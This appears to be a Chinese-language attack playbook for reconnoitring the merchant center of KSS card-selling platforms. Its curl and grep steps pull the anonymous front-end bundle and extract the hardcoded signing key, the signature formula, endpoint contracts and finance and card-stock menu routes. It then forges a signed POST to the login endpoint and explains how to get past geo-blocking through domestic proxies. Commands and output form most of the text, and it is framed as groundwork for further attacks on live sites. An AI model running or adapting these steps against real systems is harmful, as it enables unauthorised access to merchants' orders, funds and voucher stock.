# KSS 系商家中心（/merchant/）前端 bundle 零凭据可读：独立 API 根、签名口径与 33 条契约、26 条供货/接单菜单全量泄露

## 一句话

`/merchant/` 是**独立开通的商家中心 SPA**（不是 admin 的子路由），与后台 admin 完全分离。其主 bundle 匿名可读，明文暴露：

- **API 根 = `/merchant/`**（`baseURLSuffix:"merchant/"`，不是 `/admin/`）；
- **签名作用域 = `front`**：`md5(md5(md5("front"+KEY)+ts))+ts`，KEY 明文硬编码；
- **33 条商家端 action×method 契约**；
- **26 条供货商/接单/财务菜单**（供货商品、采购商品、接单订单、供货结算、提现列表、兑换凭证库存）；
- 专属登录门码 `710000`「商户中心请登录后操作」与 `400` 分支的 `data.url` 服务端可控跳转契约。

**边界（不夸大）**：零凭据只拿到**静态壳 + 契约**，未取得任何商家会话、订单、兑换凭证或资金数据。

## 前置条件

- 目标为 KSS/卡速售（kasushou）系发卡平台，部署了独立商家中心。
- **出口很关键**：该类站点常常对境外/平台直连在 TLS 握手后应用层零字节 EOF；需经**国内 HTTP 代理**出口（本实例用 CONNECT 隧道 + 国内代理 IP:8888）。先用 curl 直连试，000/TLS EOF 就换国内代理。
- 零账号 / 零 Cookie / 零 Sign / 零参数，全程只读 GET。
- 串行、间隔 ≥2.5s。

## 步骤

### S1 路径形态判定：证明 `/merchant/` 是独立重写模块（不是 SPA 兜底）

```bash
H=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 五条路径全部应逐字节同一壳
for P in /merchant/ /merchant/index/ /merchant/index/index /merchant/index/login /merchant/zzqNoSuch-2a4965a9; do
  curl -sS -k --noproxy '*' -o /dev/null \
    -w "$P -> %{http_code} %{size_download}B\n" "$H$P" -H "User-Agent: $UA"
  sleep 2.6
done

# 对照：/application 命名空间若未挂载，则任意 action 都落前台兜底骨架
for P in /application/merchantcenter/servelogin /application/merchantcenter/userprofile /application/zzqNoSuch-2a4965a9; do
  curl -sS -k --noproxy '*' -o /dev/null -w "$P -> %{http_code} %{size_download}B\n" "$H$P" -H "User-Agent: $UA"
done
```

实例实测：

| 路径 | 状态 | 体积 | md5 |
|---|---|---|---|
| `/merchant/`、`/merchant/index/`、`/merchant/index/index`、`/merchant/index/login`、`/merchant/zzqNoSuch-*` | 200 | **24,573B** | `8dd2b3e9f04d979fc78b5efa7892ccb3`（五条全同） |
| `/application/merchantcenter/servelogin`、`/application/merchantcenter/userprofile`、`/application/zzqNoSuch-*` | 200 | **18,142B** | `86e23b55d522b2353d73d0746cd014e4`（三条全同） |

**判读**：含随机 action 的五条 `/merchant/*` 逐字节同一壳 ⇒ 服务端对首段 `merchant` 有独立重写、该模块真实开通（**路径形态不构成 action 判据**）；`/application` 三条全为前台 SPA 兜底 ⇒ 该命名空间未挂载。

壳为 Vue SPA 骨架，引用 `/template/merchant/default/static/js/{element-ui.<hash>,vue.<hash>,app.<hash>}.js`，`apple-mobile-web-app-title="merchart-pro"`（注意拼写）。

**跨站对照（判"是否真开通"的实用判据）**：同族另一站点 `/merchant/` 与 `/merchant/index/index` 恒回 **1,554B** 授权拦截页（`该网站暂时无法访问／当前功能非预期或已过期`）⇒ 该站商家中心未开通。**体积差（24,573B 真壳 vs 1,554B 拦截页）就是开关状态判据。**

### S2 取主 bundle（零凭据）

```bash
# bundle 名从 S1 的壳页 <script src> 里现取，哈希随构建变化，不要抄死值
curl -sS -k --noproxy '*' "$H/merchant/" -H "User-Agent: $UA" -o merchant_index.html
grep -oE '/template/merchant/default/static/js/[a-z0-9._-]+\.js' merchant_index.html

curl -sS -k --noproxy '*' "$H/template/merchant/default/static/js/app.<hash>.js" -o merchant_app.js -w '%{http_code} %{size_download}\n'
# 实例：200 / 1,272,934B / md5=8b694415b134a04bfe067271829b6855 / application/javascript
```

### S3 从 bundle 提四类关键情报

```bash
# ① API 根与签名口径
grep -oE 'baseURLSuffix:"[^"]*"' merchant_app.js          # "merchant/"
grep -oE 'baseURL:"[^"]*"' merchant_app.js                # ""
grep -oE 'getBaseURLSuffix[^}]*(10,)}' merchant_app.js    # location.pathname 首段 + "/"
grep -oE '["'"'"']front["'"'"']\+[A-Za-z_$]{1,8}' merchant_app.js   # 签名作用域 front + KEY 变量

# ② 状态码契约（决定后续该怎么打）
grep -oE '41[0-9]{4}|71[0-9]{4}|statusName:"[^"]*"' merchant_app.js
grep -oE 'loginRSA:(true|false)|tokenName:"[^"]*"|storage:"[^"]*"' merchant_app.js
grep -oE 'routesWhiteList:\[[^]]*\]' merchant_app.js

# ③ 33 条 action×method 契约（真机 = /merchant/ + path）
grep -oE '(GET|POST|PUT|DELETE) /[a-z_/0-9]+' merchant_app.js | sort -u

# ④ 菜单树（业务语义）
grep -oE 'path:"/[a-zA-Z0-9/_:.-]+",[^}]{0,80}(title|name):"[^"]*"' merchant_app.js
```

实例提取结果：

**配置**：`publicPath:"/template/merchant/default"`、`routerMode:"hash"`、`assetsDir:"static"`、`VUE_APP_VERSION:"2.9.0"`、`VUE_APP_RANDOM:"Sun, 16 Aug 2026 02:16:05 GMT-<org>"`

**请求契约**：`baseURL:""`、**`baseURLSuffix:"merchant/"`**、`successCode:[200,0,"200","0"]`、`statusName:"code"`、`loginRSA:false`（**口令明文提交**）、`tokenName:"token"`、`storage:"localStorage"`、`routesWhiteList:["/login","/register","/callback","/404","/403"]`

**签名**：`getReqSign()` = `md5(md5(md5("front"+KEY)+ts))+ts`，KEY 明文硬编码于 bundle（本例 32hex）。请求拦截器**无条件**写 `headers["Sign"]`；有 token 时加 `Authorization: Bearer`。

> **这是本条最有价值的单点**：商家中心的签名作用域是 **`front`**，不是 `admin`。按 admin scope 去算 Sign，方法层面就错了 —— 之前所有"Sign 错误"的结论都要重新核对作用域。

**状态表**：`410000`「用户没有权限(令牌失效、用户名、密码错误、登录过期)」→ 清会话跳 `/login`；**`710000`「商户中心请登录后操作」→ 前端跳 `/application/merchantcenter/servelogin`**；`400` → `push({path: t.data.url})`（**服务端可控跳转契约**，需单独评估开放重定向/钓鱼面）。

**33 条 action×method（真机 = `/merchant/` + path）**：

```
GET  /notice/get_list        POST /notice/clear_notice
GET  /search/getList         POST /serve/get_version
GET  /cacheClear             GET  /index_statics
GET  /sys_config             POST /serve/renew_sys_spec
POST /serve/renew_sys        POST /serve/upgrade_sys_spec
POST /serve/upgrade_sys      POST /serve/update_sys
POST /serve/change_host      GET  /goods_statics
GET  /goods_statics_trend    GET  /goods_statics_list
GET  /user_statics           GET  /user_statics_trend
GET  /buy_statics_today      GET  /buy_statics
GET  /publicKey              POST /login
POST /socialLogin            GET  /info
GET  /logout                 POST /register
GET  /router/ruleList        GET  /qrlogin
POST /check_qrlogin          GET  /admin/bind_qrcode
POST /admin/check_bind_qrcode GET  /expireToken
GET  /refreshToken
```

**26 条商家端菜单（供货商/接单侧，高价值业务语义）**：

- 商品管理：`list` 商品列表 / `add` 添加商品 / `edit/:id` 编辑商品 / `goodstpl` 商品模板 / `pricereadydata` 定价模板 / `tags` 属性管理 / `spec` 规格组合 / **`cardstock` 兑换凭证库存** / `goodsattr` 商品规格
- 订单列表：`list` 订单列表 / `complain` 投诉管理
- 财务管理：`supplyDetail` 资金明细 / `bookeddetail` 入账明细 / **`supplysettled` 供货结算** / **`membercollect` 提现列表** / `membercollectway` 提现方式
- 接单管理：`order` **接单订单** / `config` 接单配置 / `goodsMer` **供货商品** / `goodsUser` **采购商品**

**硬编码静态密钥**：`VUE_APP_SECRET_KEY`（344 字符 base64，与同平台 admin bundle 同值）；无 `AccessKey`/`SecretKey`/`appSecret` 字面量。

### S4 是否真的挂了服务端分发器（1~2 发闭合，别跳）

24,573B 的壳只证明**前端**存在。要判定 `/merchant/` 后是否有真实 PHP/服务端分发器：

```bash
# 空体 POST + 带 front 作用域的 Sign（照 S3 公式算），看是否回业务错误码
TS=$(date +%s)
SIGN=$(printf 'front%s' "$KEY" | md5sum | cut -d' ' -f1)      # 第一层
# …按 md5(md5(md5("front"+KEY)+ts))+ts 逐层算完
curl -sS -k --noproxy '*' -X POST "$H/merchant/login" \
  -H "Sign: $SIGN" -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Origin: $H" -H "Referer: $H/merchant/" --data-binary '' \
  -w '\n[%{http_code} %{size_download}B]\n'
```

判据：回 `33B「签名错误」` / `42B` / `710000` 之类的**业务错误码** ⇒ 真实挂载（分发器在跑）；仍回 24,573B 壳 ⇒ 仅静态前端，本条停在"契约泄露"。

## 判据汇总

1. `/merchant/*`（含随机 action）逐字节同一壳，且体积显著大于授权拦截页（本例 24,573B vs 1,554B）；
2. `/application/*` 任意 action 落同一前台兜底骨架（证明该命名空间未挂载）；
3. 主 bundle 匿名 200 且可 grep 出 `baseURLSuffix` / `front` 作用域签名 / action 清单 / 菜单树；
4. （可选）空体 POST `/merchant/login` 带正确的 front Sign 回业务错误码 ⇒ 服务端分发器存在。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全路径 TLS 握手后应用层零字节 EOF / curl 000 | 境外/平台直连被前置层掐断；换**国内 HTTP 代理**出口（CONNECT 隧道） |
| 某条路径 502 但其它正常 | 该代理节点到源站不稳；换出口节点重试同一发 |
| `/merchant/` 回 1,554B 左右的小页面 | 商家中心**未开通**（授权拦截页），本条不成立；别把体积差当误报 |
| 随机 action 回 404 | 该站不是"首段重写"型；改用具体 action 名再判 |
| bundle 404 | 哈希抄错了；从壳页 `<script src>` 现取 |
| tenant 混用 admin 的 Sign | 商家中心作用域是 `front` 不是 `admin`，换错必回签名错误 |
| 把 24,573B 壳当"后台已拿下" | 壳只是前端骨架，零业务数据；必须走 S4 才能定性服务端 |

## 影响边界（如实，不夸大）

- 交付的是**匿名可读的商家端完整契约 + 菜单 + 签名口径**：足以把后续所有针对 `/merchant/` 的探测从"猜路径"变成"照抄"。
- **未**取得任何商家会话、订单、兑换凭证或资金数据 ⇒ 不构成"后台管理权限"或"兑换凭证获取"的达成。
- `400 → push({path: t.data.url})` 是**服务端可控跳转的契约证据**，但未实测某接口真的返回外部 URL，按"待验证面"记录，不要直接写"开放重定向"。
- 硬编码 `VUE_APP_SECRET_KEY` 的利用价值取决于它参与的服务端校验（若仅前端混淆则价值低），需另证。